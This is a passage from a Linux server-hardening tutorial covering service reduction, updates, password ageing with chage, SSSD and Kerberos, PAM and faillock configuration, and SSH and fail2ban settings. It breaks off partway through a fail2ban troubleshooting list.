---
title: Hardening and audit
description: Make a server harder to attack, control passwords and logins with PAM, record who did what, and find the ways to become root.
sidebar:
  label: Hardening and audit
  order: 14.5
---

*Tested on Ubuntu 26.04.1 LTS with sudo-rs, OpenSSH 10 and auditd.*

```story
11,000 strangers rattle at the door every night.
That is normal. You put a server on the internet, and somebody tries the handle. They are programs, they do not mean you. But 40 of the attempts used the name `tom`.
You look: the account still exists. It may still use `sudo`. In its `authorized_keys` lie three keys. One of them has the comment `tom@old-laptop`. Tom sold this laptop last year. **Where is it now?**
```

```guess
? How long does it take until somebody tries to log in on a new server on the internet?
- About a month
- About a week
+ Often less than an hour
! Programs go through all addresses of the internet, day and night. They do not look for you. They look for **anybody** who has left a door open. The good news: whoever closes the simple doors is no longer interesting for them.
```

## The basics first

Nobody can build a server into which nobody can get. That is not the goal. The goal: each wall costs the attacker time, and somebody notices it.

```scene
title An attack is a staircase. Each step can be the last one
b bad 0,1.6 "Attacker"
a key 30,1.2 "1 Door" "a weak password"
u person 53,0.8 "2 Inside" "a normal user"
r crown 77,0.4 "3 root" "a wrong setting"
d db 100,0 "4 The data"
step The attacker finds a door: an old account with a simple password. **Keys instead of passwords** stop it here. | b>a "test123" red | hi a
step Inside, the attacker is only a normal user, and looks around. | a>u "in" red | hi u
step A script that everybody may write, and root runs it every night. **Correct rights** stop it here. | u>r "wait for 3:14" red | hi r
step Now the attacker owns the machine. **Logs on another server** still tell the story. | r>d "copy" red | hi d
```

Do these six things first. They cost an afternoon and close most of the doors:

```cards
gear | Update | Automatically, every night
key | Keys only | No login with a password over SSH
no | Remove | Every service and every account that nobody needs
firewall | Close | Only the ports that you can explain
parcel | Backup | On another machine, and tested
eye | Look | Somebody reads what the logs say
```

:::tip[First visit?]
Do the six things. Then read [From user to root](#6-from-user-to-root-the-usual-ways). It changes how you see a server. PAM and audit rules are for later.
:::

## Why this matters

A test server had a user `test` with the password `test123`, for one afternoon. Nobody removed it. Six
months later it was found by a program that tries passwords all day. From there, a wrong file permission
gave root rights. Nobody could say what the attacker had read, because nothing had been recorded.

Each part was small. Hardening means closing these small doors, and having a record when one was open.

## Objectives

After this page you can:

- list the doors of a server: ports, accounts, root programs, updates
- explain what PAM does and lock an account after wrong passwords
- find the usual ways from a normal user to root
- record changes to important files, with the name of the person
- detect changed files with checksums
- plan the first hour after a break-in

## Prerequisites

- [Users and permissions](/linux/03-permissions/)
- [systemd](/linux/07-systemd/), [SSH](/linux/12-ssh/), [Firewalls](/linux/13-firewalls/) and [AppArmor and SELinux](/linux/14-mandatory-access/)

## Mental model

An attacker needs several steps. Each layer should stop or at least show one of them.

```mermaid
flowchart LR
  A[Attacker] -->|open port| B[Service]
  B -->|bug or password| C[Normal user]
  C -->|wrong permission| D[Root]
  D --> E[Data, other servers]
  F[Fewer services, firewall] -.-> A
  G[Updates, keys, PAM] -.-> B
  H[Permissions, sudo, AppArmor] -.-> C
  I[Audit, logs on another server] -.-> D
```

Ask two questions for each layer: **what does it stop?** And: **if it fails, do I see it?**

## In depth

### Security in plain words

Think of a house. You lock the door, but you also close the windows, you do not leave the jewels on the table, and you tell the neighbour to look after it. No single measure is perfect. Together they make a burglary long, loud and not worth it. This is **defence in depth**.

Two more ideas return in every section:

- **Least privilege:** give each person and program only what they need for their work. A cleaner needs no key for the safe.
- **Assume that one layer fails.** Then ask what stops the attacker next, and how you would notice it.

Start with the question "what do I have, and who wants it?" A test machine without data needs less than a database with customers.

**Why so few rights?** Because of the day when something goes wrong. If a person makes a mistake, or somebody breaks into a program, the damage is only as big as the rights of this person or program. The employee with the key for the coffee machine cannot empty the safe, not even by accident. This is called **least privilege**.


### 1. Fewer doors

```boxes
title The best lock is a wall without a door
row A service that you protect
seg can have a hole | and needs updates for ever | orange
row A service that you remove
seg nobody can break in | through something that is not there | green
```

A service that does not run cannot be attacked. Look at what listens:

```console
$ sudo ss -tulpn
udp UNCONN 0  0      0.0.0.0:111    0.0.0.0:* users:(("rpcbind",pid=4054,fd=5),("systemd",pid=1,fd=142))
udp UNCONN 0  0    127.0.0.1:323    0.0.0.0:* users:(("chronyd",pid=1161,fd=4))
udp UNCONN 0  0      0.0.0.0:51792  0.0.0.0:* users:(("rpc.mountd",pid=5269,fd=4))
```

The columns are explained on the [Networking page](/linux/11-networking/#listening-sockets-ss). Here, the address and the program matter:

1. `127.0.0.1` can be reached only from the machine itself. This is fine.
2. `0.0.0.0` (or `[::]`) can be reached from everywhere, unless a firewall blocks it.
3. For each of these lines ask: who needs it? Here, `rpcbind` and `rpc.mountd` came with an NFS server that was installed for a test.

Remove what nobody needs:

```bash
sudo systemctl disable --now nfs-server rpcbind.socket rpcbind.service
sudo apt purge nfs-kernel-server
```

Purge is better than disable, because a package that is not there needs no updates.

**Services that you should never see today:** Telnet, `rsh`, classic FTP and TFTP send everything as readable text, also the password. The replacements are `ssh`, `sftp` and `https`. Find them with `sudo ss -tulpn` (ports 23, 514, 21 and 69), and remove their packages.

**And from outside?** `nmap` shows which doors a stranger finds open. It is explained on the [Networking page](/linux/11-networking/#more-tests-you-will-need).

### 2. Updates

Most successful attacks use bugs that were repaired long ago. Ubuntu installs security updates every day with
`unattended-upgrades`. Check that it works, and that somebody restarts the machine:

```bash
systemctl status unattended-upgrades
sudo less /var/log/unattended-upgrades/unattended-upgrades.log
cat /var/run/reboot-required
```

The file `/var/run/reboot-required` exists only when a restart is needed. An updated library also helps only after the programs
that use it have been restarted. `sudo needrestart` shows them.

For machines that must not restart often, **Livepatch** (part of Ubuntu Pro) and `kpatch` on Red Hat repair some holes in the running kernel. They move the restart to a better day, but they do not replace it.

How can you repair a kernel that is running? The patch is a module with a corrected version of **one function**. The kernel changes the beginning of the old function into "go there instead". In plain words: the wrong page stays in the book, and a note on it says "read page 312". This works only for selected security holes in single functions. It does not bring a new version of the kernel, and it does nothing for OpenSSL or glibc, which are not in the kernel. So still plan a restart every few months.

**Which packages want the restart?** `cat /var/run/reboot-required.pkgs` lists them. By default, Ubuntu does not restart by itself. If a machine may do this at night, write into `/etc/apt/apt.conf.d/52my-reboot`:

```text
Unattended-Upgrade::Automatic-Reboot "true";
Unattended-Upgrade::Automatic-Reboot-Time "04:00";
```

**The CPU needs updates as well.** Inside the CPU there is a small program, the **microcode**. Some security holes can be repaired only there. The packages are `intel-microcode` and `amd64-microcode` (on Red Hat `microcode_ctl`). The CPU forgets the new code when the power goes off. So it is loaded again at every start, very early, out of the initramfs. Why so early? The new code can bring new abilities to the CPU. The kernel looks at the abilities only once, at the beginning, and then chooses its protection against faults such as Spectre. `grep -m1 microcode /proc/cpuinfo` shows the version, and `sudo dmesg | grep microcode` shows when it was loaded.

**Where do you hear about a new hole?**

| Source | For |
| --- | --- |
| `ubuntu.com/security/notices` (USN), `pro security-status` | Ubuntu |
| Red Hat advisories (RHSA), `dnf updateinfo list` | Red Hat |
| The CISA list *Known Exploited Vulnerabilities* | Holes that attackers **really use**. Repair these first |
| The mailing list *oss-security* | All open source, very early |
| The mailing list *ubuntu-security-announce* (subscribe at `lists.ubuntu.com`) | Each USN as a mail |
| CERT teams (in the USA `cert.org` and CISA, and one in most countries) | Warnings about large holes in all products |

Exams also ask for two names from the past. **Bugtraq** was the famous mailing list for new holes. **CIAC** was the security team of the US Department of Energy. Both no longer exist.

**A number for the danger: CVSS.** Each known hole has a name, for example `CVE-2024-3094`, and a number from 0 to 10. From 7 on, it is high, and from 9 on critical. But the number does not know **you**. A 9.8 in a program that nobody can reach is less urgent than a 7.5 on your public web server. So ask three questions: do we have it, can somebody reach it, and is it already used?

### 3. Accounts and passwords

```bars
title Somebody has stolen a badly protected list. How long until a password in it is guessed?
8 random small letters | 4 | seconds | red
4 random words | 25 | hours | orange
10 random mixed characters | 50 | about 20 years | green
6 random words | 75 | thousands of years | green
```

We calculated this with 100 billion tries per second, against a **fast** hash. Linux uses a slow one on purpose (see below), so there it takes much longer. "Random" is important: a word with a year behind it falls in the first minute, however long it is. And an SSH key cannot be guessed at all.

Each line in `/etc/shadow` has nine fields, separated by `:`:

```text
mia:$y$j9T$...:20809:0:90:7:::
```

| Field | Here | Meaning |
| --- | --- | --- |
| 1 | `mia` | Name |
| 2 | `$y$...` | **Hash** of the password: a number that was calculated from it. Nobody can calculate the way back. `$y$` is yescrypt, the default, and it is slow on purpose. Behind it stands a random **salt**, which goes into the calculation. So two people with the same password have different hashes, and an attacker cannot use a ready list of hashes. `!` or `*` at the beginning means that no password works. An SSH key still works |
| 3 | `20809` | Day of the last change, counted from 1970-01-01 |
| 4 | `0` | Days before it may be changed again |
| 5 | `90` | Days until it must be changed |
| 6 | `7` | Days of warning before that |
| 7, 8 | empty | Days until the account is locked after that, and the day on which the account ends |
| 9 | empty | Reserved. Not used until today |

Normally you do not edit these files by hand. If a line is broken and you must, use `sudo vipw` for
`/etc/passwd` and `sudo vipw -s` for `/etc/shadow`. They lock the file, so that no other program changes it at the
same time. For the dates, `chage` does it:

```console
$ sudo chage -M 90 -W 7 mia
$ sudo chage -l mia
Last password change					: Dec 22, 2026
Password expires					: Mar 22, 2027
...
$ sudo passwd -S mia
mia P 2026-12-22 0 90 7 -1
```

After the name: `L` means locked, `P` a usable password, and `NP` no password. Then come the date of the last change, and the fields 4 to 7. `-1` means "not set". For somebody who stays until a certain day, use
`sudo chage -E 2027-06-30 mia`.

**A locked password does not lock an SSH key.** To really stop an account, use both:

```bash
sudo usermod --lock --expiredate 1 mia
sudo loginctl terminate-user mia
```

`--expiredate 1` means "day 1 after 1970-01-01". That is long ago, so the account has expired. An expired account cannot log in at all, also not with a key. The second command ends the open sessions.

Regular forced password changes are no longer recommended by NIST and others, because people then choose
`Summer26!` after `Spring26!`. Better: long passwords, a second factor, and a change after an incident. Some
rules in companies still ask for it. Then use `chage`.

**A second factor** means: something that you know or have, **and** a second thing. For SSH, there are two good ways:

1. **A hardware key** (such as a YubiKey). `ssh-keygen -t ed25519-sk` creates a key that works only while the device is plugged in and you touch it. The server needs no change at all. (We have no such device, so this is from the manual.)
2. **A code from a phone**, a new one every 30 seconds. On the server, this needs a PAM module and three settings. The steps are on the [SSH page](/linux/12-ssh/#a-key-and-a-code-from-the-phone).

**Many servers, one list of people.** With 100 servers, nobody wants to create each user 100 times, and nobody finds all accounts of a person who leaves. Companies keep users in a central directory (**LDAP**, Active Directory). On each server, **SSSD** asks this directory, and `getent passwd NAME` finds the user although no line is in `/etc/passwd`. How does the system know where to look? The file `/etc/nsswitch.conf` has a line for it:

```text
passwd:         files systemd sss
```

It is read from left to right: first the local files, then the dynamic users of systemd, then `sss`, which is SSSD. Every program that asks for a user goes this way.

**`getent passwd ad.user` prints nothing, but local users work.** Check in this order:

1. Is `sss` in the lines `passwd` and `group` of `/etc/nsswitch.conf`? Without it, nobody asks SSSD.
2. Does it run? `systemctl status sssd`, and `sudo sssctl domain-status DOMAIN` says `Online` or `Offline`.
3. Does it reach the directory? DNS must know the domain controllers (`dig +short -t SRV _ldap._tcp.example.com`), and a firewall must let the way free.
4. Is the clock right? Kerberos refuses a difference of more than 5 minutes.
5. Is it an old answer? SSSD remembers answers, also "this user does not exist". `sudo sss_cache -E` marks all of them as old.
6. The logs are in `/var/log/sssd/`. Set `debug_level = 6` in `/etc/sssd/sssd.conf` for more.

**The domain controller cannot be reached. Can people still log in?** Yes, if `cache_credentials = true` is set. SSSD then keeps a protected form (a hash) of the last good password. It works only for people who have logged in on this server before. `offline_credentials_expiration` limits it to some days. Still keep one local account for emergencies. *(An overview from the documentation. Not tested here.)*

**Kerberos** often belongs to such a directory. You type your password once, and a central server gives you a **ticket** with a time stamp. You show this ticket to all other servers, so the password never travels to them. This is why the clocks must agree: with a difference of more than 5 minutes, every ticket looks old or false.

**Two commands that look alike:**

| Command | Effect |
| --- | --- |
| `sudo chage -d 0 lena` (or `sudo passwd -e lena`) | The **password** is old. At the next login, Lena must choose a new one |
| `sudo chage -E 1 tom` | The **account** is closed. Tom cannot log in at all. (Take 1 and not 0: some programs read 0 as "never ends") |

`-d` sets the day of the last change. Day 0 is 1 January 1970, so the password counts as very old:

```console
$ sudo chage -l q1
Last password change                                    : password must be changed
Password expires                                        : password must be changed
Password inactive                                       : password must be changed
```

**A new rule does not change old accounts.** `PASS_MAX_DAYS`, `PASS_MIN_DAYS` and `PASS_WARN_AGE` in `/etc/login.defs` are only a form that is copied when an account is **created**. For everybody who is already there, use `sudo chage -M 365 lena`.

**Is the list in order?** `sudo pwck -r` checks `/etc/passwd` and `/etc/shadow` and changes nothing: do all lines have the right number of fields, do the home directories and shells exist? `grpck` does the same for groups.

**What kind of hash is it?** The beginning of field 2 says it:

| Beginning | Method |
| --- | --- |
| `$1$` | MD5, 1000 times over. Very old. One graphics card tries many millions of words per second. Change such passwords |
| `$5$`, `$6$` | SHA-256 and SHA-512, used many times over. Still acceptable |
| `$y$` | yescrypt, today's default. It is slow and needs memory, and this disturbs attackers |

If field 2 is **empty**, no password is needed at all. SSH refuses such an account anyway, because `PermitEmptyPasswords no` is the default of sshd. But at the console, anybody can come in.

**`Your account has expired`, and the person has come back.** `-1` removes a date:

```console
$ sudo chage -E -1 -M -1 zoe
$ sudo chage -l zoe
Last password change                                    : Dec 23, 2026
Password expires                                        : never
Password inactive                                       : never
Account expires                                         : never
Minimum number of days between password change          : 0
Maximum number of days between password change          : -1
Number of days of warning before password expires       : 7
```

`-E -1` removes the end of the account. `-M -1` switches off the ageing of the password. Do this for accounts of programs, because nobody is there to choose a new password. An expired password also stops their logins with an SSH key and their cron jobs.

**The user of the directory has no home.** On a new server, SSSD knows the user, but nobody has created `/home/lena`. PAM can do it at the first login:

| System | Command |
| --- | --- |
| Ubuntu | `sudo pam-auth-update --enable mkhomedir` |
| Red Hat | `sudo dnf install oddjob-mkhomedir`, `sudo authselect enable-feature with-mkhomedir`, and `sudo systemctl enable --now oddjobd` |

**The password is right, and the login is refused.** The log says `pam_sss(sshd:account): Access denied for user lena`. The first question ("is it really Lena?") was answered with yes. The second ("may Lena come in **here**?") was answered with no. The rule is `access_provider` in `/etc/sssd/sssd.conf`. For example, `simple` together with `simple_allow_groups = ops` lets in only the group `ops`. For Active Directory, `sudo realm permit -g ops` writes such a rule. *We did not run this and the table above.*

**Connect a machine to an LDAP directory.** This is the setup that comes before the search for faults above. *It follows the documentation, and we did not run it.*

1. Install it: `sudo apt install sssd sssd-ldap ldap-utils` (Red Hat: `sudo dnf install sssd openldap-clients`).
2. Ask the directory by hand first. `ldapsearch` is to LDAP what `dig` is to DNS:

   ```bash
   LDAPTLS_CACERT=/etc/ssl/certs/company-ca.pem \
     ldapsearch -x -H ldaps://ldap.example.com -b dc=example,dc=com '(uid=lena)'
   ```

   `LDAPTLS_CACERT` names the certificate of your company. Without it, you see `Can't contact LDAP server`, although the server is well. `-x` is a simple login, here without a name. `-H` is the server, `-b` the place in the tree where the search begins, and the last word is the question. With `-D NAME -W`, you log in and are asked for the password.
3. Write `/etc/sssd/sssd.conf`:

   ```ini
   [sssd]
   services = nss, pam
   domains = example.com

   [domain/example.com]
   id_provider = ldap
   auth_provider = ldap
   ldap_uri = ldaps://ldap.example.com
   ldap_search_base = dc=example,dc=com
   ldap_tls_cacert = /etc/ssl/certs/company-ca.pem
   cache_credentials = true
   ```

4. `sudo chown root:root /etc/sssd/sssd.conf` and `sudo chmod 600` on it. Others must never be able to read or write it. (From SSSD 2.10 on, for example on Red Hat 10, the service itself changes this to `root:sssd` and mode 640. That is right, so leave it.)
5. Keep a root shell open now, because this step changes PAM. Red Hat: `sudo dnf install oddjob-mkhomedir`, then `sudo authselect select sssd with-mkhomedir`, then `sudo systemctl enable --now oddjobd`. Ubuntu: `sudo pam-auth-update --enable mkhomedir`.
6. `sudo systemctl enable sssd` and `sudo systemctl restart sssd` (it may already run with the old settings). Then test: `getent passwd lena` and `id lena`.

`id_provider` answers "who is this?", and `auth_provider` checks the password.

**Active Directory** is easier, because `realm` writes everything for you. Install it with `sudo apt install realmd` (Red Hat: `sudo dnf install realmd`). `realm discover` then lists the other packages that are missing:

```bash
realm discover example.com              # is it there? What is missing here?
sudo realm join -U admin example.com    # join. Writes sssd.conf and a key for this machine
realm list                              # what is joined now?
sudo realm leave                        # go out again
```

Before that, two things must be right: DNS, and the clock. *Winbind* is the other way, from the Samba project. You find it on file servers with Samba (`wbinfo -u` lists the users).

**Look at your Kerberos tickets:** `kinit lena` gets one, `klist` shows it with its times, and `kdestroy` throws it away. The settings are in `/etc/krb5.conf`. The key of the machine is in `/etc/krb5.keytab`, and `sudo klist -k` lists it. `Clock skew too great` means that the clocks differ.

**Are the passwords of your users good?** You can test it, but only **with written permission**. Copy the hashes to a machine without a network. Let John the Ripper or hashcat guess for a limited time, with lists of words. Report only which accounts were weak, never the passwords. Demand new passwords from them. Then delete the hashes and all results, also the file in which the tool keeps what it has found (*pot file*).

### 4. PAM: who asks for the password?

```scene
title PAM: all programs ask the same receptionist
a terminal 0,0 "ssh"
b crown 0,1.1 "sudo"
c pc 0,2.2 "login"
p list 50,1.1 "PAM" "goes down a list"
y clock 100,0 "Too many tries?" "pam_faillock, optional"
x lock 100,1.1 "Password right?" "pam_unix"
z phone 100,2.2 "Code right?" "optional"
a -- p
b -- p
c -- p
p -- x
p -- y
p -- z
```

`sshd`, `sudo` and `su` do not check passwords themselves. They ask **PAM**, a set of small modules. Each
program has a file in `/etc/pam.d/`, and most of them include the common ones:

```console
$ grep -vE '^#|^$' /etc/pam.d/common-auth
auth	[success=1 default=ignore]	pam_unix.so nullok
auth	requisite			pam_deny.so
auth	required			pam_permit.so
auth	optional			pam_cap.so
```

Each line has three parts: the **kind** of question, **how much** the answer counts, and the **module** with its options. `nullok` allows an empty password. Do not worry: an empty password still does not work over SSH.

Read it from top to bottom:

1. `pam_unix.so` compares the password with `/etc/shadow`. `success=1` means: if it is right, **skip one line**.
2. If it was wrong, we reach `pam_deny.so`. It always says no, and `requisite` stops here.
3. If it was right, we jumped to `pam_permit.so`, which says yes.

| First word | It decides |
| --- | --- |
| `auth` | Is this really the person? |
| `account` | May this account log in now? (expired, wrong time) |
| `password` | Is the new password good enough, and where is it stored? |
| `session` | What to do at login and logout (limits, home directory, log) |

| Second word | Meaning |
| --- | --- |
| `required` | Must succeed. The others still run, and the attacker does not see which one failed |
| `requisite` | Must succeed. Stops at once |
| `sufficient` | If it succeeds and nothing failed before, this is enough |
| `optional` | The result is ignored in most cases |

:::caution
A mistake in PAM can lock everybody out, also `sudo`. Keep a second root shell open, and test with a new
login before you close it.
:::

**Better passwords.** `sudo apt install libpam-pwquality` adds this line to `common-password` by itself:

```text
password	requisite			pam_pwquality.so retry=3
```

The rules are in `/etc/security/pwquality.conf`. Set `minlen = 14`. Length helps more than special characters.

**Lock after wrong passwords.** `pam_faillock` is installed, but not active. In plain words: it is a doorkeeper with a list. For each wrong password, the name gets a mark. After three marks, nobody with this name comes in for ten minutes, not even with the right password. The module has three jobs, so its name appears three times:

| Word | Job |
| --- | --- |
| `preauth` | **Before** the password: are there already too many marks? Then refuse |
| `authfail` | **After a wrong** password: make a mark |
| `authsucc` | After a right password: delete the marks. On Ubuntu, the `account` line does this job, as you will see |

On Ubuntu, you do not edit
the `common-*` files. You describe the module in two files, and `pam-auth-update` builds the rest:

```text
# /usr/share/pam-configs/faillock
Name: Lock an account after failed logins
Default: no
Priority: 1000
Auth-Type: Primary
Auth-Initial:
	required pam_faillock.so preauth
Auth:
	required pam_faillock.so preauth
```

```text
# /usr/share/pam-configs/faillock_notify
Name: Count failed logins
Default: no
Priority: 0
Auth-Type: Primary
Auth:
	[default=die] pam_faillock.so authfail
	sufficient pam_faillock.so authsucc
Account-Type: Additional
Account:
	required pam_faillock.so
```

The lines below `Auth:` start with a tab. What the words mean:

| Field | Meaning |
| --- | --- |
| `Name` | The text in the menu of `pam-auth-update` |
| `Default: no` | Do not switch it on by itself |
| `Priority` | The order. A higher number comes first: 1000 puts `preauth` before the password check (`pam_unix` has 256), and 0 puts the others behind it |
| `Auth-Type: Primary` | Put it into the block of modules that can decide. `pam-auth-update` then calculates the numbers in `success=` |
| `Auth-Initial:` | The lines to use if this module stands first in the file. `Auth:` is for every other place |
| `Account-Type: Additional` | Put it **behind** the block, so that it always runs |

Now switch it on and look at the result:

```console
$ sudo pam-auth-update --enable faillock faillock_notify
$ grep -vE '^#|^$' /etc/pam.d/common-auth
auth	required pam_faillock.so preauth
auth	[success=3 default=ignore]	pam_unix.so nullok try_first_pass
auth	[default=die] pam_faillock.so authfail
auth	sufficient pam_faillock.so authsucc
auth	requisite			pam_deny.so
auth	required			pam_permit.so
auth	optional			pam_cap.so
```

New words in this file: `try_first_pass` means "use the password that was already typed, and do not ask again". `default=ignore` means "any other answer decides nothing, go to the next line". `default=die` means "no, and stop at once". Go through it twice:

**With a wrong password:**

1. `preauth` looks at the list. Less than three marks: go on.
2. `pam_unix` says no. `default=ignore`: go to the next line.
3. `authfail` makes a mark in the list and stops. The answer is no.

**With the right password:**

1. `preauth` looks at the list and goes on.
2. `pam_unix` says yes. `success=3` **skips three lines** and lands on `pam_permit`. The answer is yes. The line `authsucc` is one of the skipped ones, so it does nothing here.
3. The program then asks the `account` lines. There, `pam_faillock` runs as the last line of `common-account`, and **deletes the marks**.

Step 3 works only with `Account-Type: Additional`. We first had `Primary`, as in several guides. Then the line stands inside the block, and `pam_unix` jumps over it. The marks stayed after a good login, so three typing mistakes within 15 minutes would have locked the account, although good logins were between them. So **test this too:** one wrong password, one right one, and then `faillock` must show an empty list.

We tried a wrong password three times, and then the right one:

```text
The account is locked due to 3 failed logins.
(10 minutes left to unlock)
```

```console
$ sudo faillock --user lab-t
lab-t:
When                Type  Source                                           Valid
2026-12-22 14:38:07 TTY   /dev/pts/0                                           V
2026-12-22 14:38:12 TTY   /dev/pts/0                                           V
2026-12-22 14:38:16 TTY   /dev/pts/0                                           V
$ sudo faillock --user lab-t --reset
```

The columns: `When` is the time, `Type` where it came from (`TTY` a terminal, `RHOST` another machine, `SVC` a service), and `Source` the terminal or the address. `V` means that the mark is **v**alid and counts. `I` means that it is too old.

The settings are in `/etc/security/faillock.conf`. The defaults:

| Setting | Default | Meaning |
| --- | --- | --- |
| `deny` | 3 | So many wrong passwords lock the account |
| `fail_interval` | 900 | Only wrong passwords within 900 seconds (15 minutes) count together |
| `unlock_time` | 600 | Locked for 600 seconds. `0` means until somebody runs `--reset` |
| `even_deny_root` | Off | Root is not locked. Leave it like this |

Do not lock forever. Otherwise, anybody who
knows a user name can lock that person out. To undo everything: `sudo pam-auth-update --disable faillock
faillock_notify`.

**With a key, PAM is only half asked.** `sshd` checks the key itself. It skips the `auth` lines of PAM. `account` and `session` still run. So:

- An account that has expired (`chage -E`) is refused, also with a key.
- `faillock` or a code from the phone in `auth` does **nothing** for a login with a key.

**The danger of `sufficient`.** If such a line succeeds, all later lines of this kind are skipped. If it fails, PAM simply goes on. So a check that stands **behind** a `sufficient` line may never be asked. Put it in front.

**A typing mistake can lock everybody out.** If PAM cannot load a module, it writes `unable to dlopen` and `adding faulty module` into the log. The line then counts as failed. With `required`, nobody gets in any more. So keep a root shell open while you change PAM.

**Three small modules:**

| Module | Use |
| --- | --- |
| `pam_nologin` | If the file `/etc/nologin` exists, only root may log in. The others see the text of the file. Sessions that are open stay open. Good for maintenance |
| `pam_wheel` | `auth required pam_wheel.so use_uid group=admins` in `/etc/pam.d/su`: only this group may use `su` |
| `pam_access` | Rules in `/etc/security/access.conf`, who may come from where |

The rules of `pam_access` are read from top to bottom, and the first match decides:

```text
+:ops:10.0.0.0/8
+:root:LOCAL cron crond
-:ALL:ALL
```

The group `ops` may come from the internal network, root may work at the console and through cron, and everybody else is refused. (`+:(ops):...` with brackets means surely the group and not a user of this name.) The other way round, nobody could log in. Keep a root shell open while you test. The last line can also stop the cron jobs of all other users, for example of `www-data`. Add a line such as `+:www-data:cron crond` for each user whose jobs must run.

**Good passwords: the strange minus sign.** In `/etc/security/pwquality.conf`:

| Line | Meaning |
| --- | --- |
| `minlen = 14` | At least this long |
| `dcredit = -1` | **At least one** digit. The minus means "demand" |
| `ucredit = -1` | At least one capital letter |
| `dcredit = 1` | Something else: a digit gives one extra **point** towards the length |
| `difok = 5` | At least five characters must be different from the old password |

**No old passwords.** `pam_pwhistory` with `remember=5` refuses the last five. Clever people then change it six times in one minute, to get back to the old one. `chage -m 1` stops this: at least one day between two changes.

**The lock survives a restart, or not.** `faillock` keeps its notes in `/run`, so they are gone after a restart. `dir = /var/lib/faillock` in `/etc/security/faillock.conf` keeps them.

**Root may choose a bad password.** If root sets a password for somebody, `pam_pwquality` only complains, and takes it:

```text
BAD PASSWORD: The password fails the dictionary check
```

A normal user would be refused. With the line `enforce_for_root` in `/etc/security/pwquality.conf`, the rules also count for root.

**A program without its own file.** If there is no file for a program in `/etc/pam.d`, PAM takes `/etc/pam.d/other`. Look at yours. On Ubuntu, it includes the same common files as the others, so a password works there. A strict server says no and writes a warning instead:

```text
auth      required  pam_warn.so
auth      required  pam_deny.so
account   required  pam_deny.so
password  required  pam_deny.so
session   required  pam_deny.so
```

**Start a script at each login.** `pam_exec` does it, for example to send a message. In `/etc/pam.d/sshd`:

```text
session  optional  pam_exec.so  /usr/local/sbin/notify-login
```

The script finds the user in `PAM_USER`, the other machine in `PAM_RHOST`, and in `PAM_TYPE` whether a session begins (`open_session`) or ends (`close_session`). `optional` is important: then an error of the script does not refuse the login. **But PAM waits until the script has ended.** If it hangs, for example because a mail server does not answer, nobody can log in by SSH any more. So give each command that uses the network a limit, such as `timeout 5 curl ...`, and keep a root shell open while you test.

**More small things about PAM.** `pam_listfile` lets in only the names in a file. For SSH, this line goes into `/etc/pam.d/sshd`:

```text
account required pam_listfile.so item=user sense=allow file=/etc/allowed onerr=fail
```

Take `account` and not `auth`, because a login with an SSH key skips the `auth` lines. **Everybody who is not in the file is locked out, also root and you. If the file is missing, everybody is.** So write the file first, with your own name in it, and keep a root shell open while you test.

The single file `/etc/pam.conf` is from old days, and it is ignored when the directory `/etc/pam.d` exists. Two modules have new names: `pam_cracklib` is now `pam_pwquality`, and `pam_tally2` is now `pam_faillock`.

**Passwords that are already known.** Attackers try lists of passwords that were stolen elsewhere. `pwquality` compares a new password with a dictionary, and you can put your own words into it, for example the name of the company. The service *Have I Been Pwned* knows many stolen ones. A program sends it only the first five signs of a checksum, never the password.

**Read the line of a wrong password:**

```text
pam_unix(sudo:auth): authentication failure; logname=tom uid=1001 euid=0 tty=/dev/pts/0 ruser=tom rhost=  user=tom
```

| Part | Meaning |
| --- | --- |
| `sudo:auth` | The program, and the group of PAM in which it happened |
| `logname`, `ruser` | Who asked |
| `uid=1001` | The number of this person |
| `euid=0` | The program itself runs as root, because it is set-UID |
| `rhost` | From which computer. Empty means: from here |
| `user` | **Whose** password was wrong |

**`unix_chkpwd: password check failed`.** A program without root rights cannot read `/etc/shadow`. So it asks this small helper. The helper checks only the password of the user who calls it. A web program that runs as `webapp` cannot check other users this way.

### 5. SSH

Ask the server for its real settings, because several files can change them:

```console
$ sudo sshd -T | grep -iE '^(permitrootlogin|passwordauthentication|x11forwarding|maxauthtries)'
maxauthtries 6
permitrootlogin prohibit-password
passwordauthentication no
x11forwarding yes
```

A good set for `/etc/ssh/sshd_config.d/00-hardening.conf`:

```text
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
X11Forwarding no
MaxAuthTries 3
AllowGroups ssh-users
```

Before you activate `AllowGroups`, put yourself into this group. Then `sudo sshd -t`, reload, and test with a
**second** connection. The reasons are on the [SSH page](/linux/12-ssh/).

What each line prevents:

| Setting | Reason |
| --- | --- |
| `PermitRootLogin no` | Everybody logs in with an own name, so the log shows who it was |
| `PasswordAuthentication no`, `KbdInteractiveAuthentication no` | No password can be guessed. Both are needed, because the second one is another way to ask for a password |
| `X11Forwarding no` | A server needs no windows |
| `MaxAuthTries 3` | Fewer attempts for each connection |
| `AllowGroups ssh-users` | A new account cannot log in until somebody decides it |

**fail2ban** blocks addresses. Install it with `sudo apt install fail2ban`. Do not change `/etc/fail2ban/jail.conf`, because updates overwrite it. Write your own settings into `jail.local`:

```ini
# /etc/fail2ban/jail.local
[DEFAULT]
ignoreip = 127.0.0.1/8 192.0.2.0/24
bantime  = 1h
findtime = 10m
maxretry = 5

[sshd]
enabled = true
```

`maxretry` failures within `findtime` block an address for `bantime`. **`ignoreip` is never blocked.** Put your own network there first, or you may lock yourself out. A name in brackets is a jail, and `[DEFAULT]` counts for all. Check and restart: `sudo fail2ban-client -t && sudo systemctl restart fail2ban`.

`fail2ban` reads the log and blocks addresses with many failures. With password logins turned off, it mainly keeps
the log short:

```console
$ sudo fail2ban-client status sshd
Status for the jail: sshd
|- Filter
|  |- Currently failed:	0
|  |- Total failed:	0
|  `- Journal matches:	_SYSTEMD_UNIT=ssh.service + _COMM=sshd
`- Actions
   |- Currently banned:	0
```

A **jail** is one rule for one service. `Currently failed` are addresses with some failures that are still counted, `Total failed` all since the start, and `Currently banned` the addresses that are blocked now. `sudo fail2ban-client set sshd unbanip ADDRESS` lets one in again, for example your own.

`Journal matches` shows in which messages of the journal it searches: those of `ssh.service`, or of a program named `sshd`. To test the way back, block an address by hand and free it again:

```console
$ sudo fail2ban-client set sshd banip 203.0.113.9
$ sudo fail2ban-client status sshd | tail -1
   `- Banned IP list:	203.0.113.9
$ sudo fail2ban-client set sshd unbanip 203.0.113.9
```

**It always says 0 failed, but the log is full of failures.** Then fail2ban looks in the wrong place. Three usual reasons:

1. **The wrong source.** `backend = systemd` reads the journal, and `logpath` a file. A service that writes only to the journal has no file, and the other way round.
